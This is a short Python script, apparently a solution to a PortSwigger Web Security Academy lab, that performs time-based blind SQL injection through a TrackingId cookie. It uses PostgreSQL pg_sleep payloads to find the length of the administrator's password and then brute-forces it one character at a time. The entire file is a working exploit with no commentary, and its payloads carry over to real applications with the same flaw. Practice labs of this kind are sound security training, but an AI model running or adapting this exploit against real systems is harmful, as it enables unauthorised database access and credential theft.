import requests, time


def determine_password_length():
    length = 1
    while True:
        payload = f"'%3BSELECT+CASE+WHEN+(username='administrator')+AND+LENGTH(password)={length}+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END+FROM+users--"
        cookies = {'TrackingId': tracking_cookie + payload}
        start_time = time.time()
        response = session.get(url, cookies=cookies)
        end_time = time.time()
        if end_time - start_time > 5:
            print(f"Password length: {length}")
            return length
        length += 1

session = requests.session()
url = 'https://0ac10026034867c383f64bed007b0004.web-security-academy.net/'
get_response = session.get(url)
tracking_cookie = get_response.cookies['TrackingId']
password_length = determine_password_length()
password = ''
for n in range(1, password_length + 1):
    letters = 'abcdefghijklmnopqrstuvwxyz0123456789'
    for c in letters:
        payload = f"'%3BSELECT+CASE+WHEN+(username='administrator')+AND+substring(password,{n},1)='{c}'+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END+FROM+users--"
        cookies = {'TrackingId': tracking_cookie + payload}
        start_time = time.time()
        response = session.get(url, cookies=cookies)
        end_time = time.time()
        if end_time - start_time > 5:
            print(f"Character {n}: {c}")
            password += c
            break
print(f"Password: {password}")


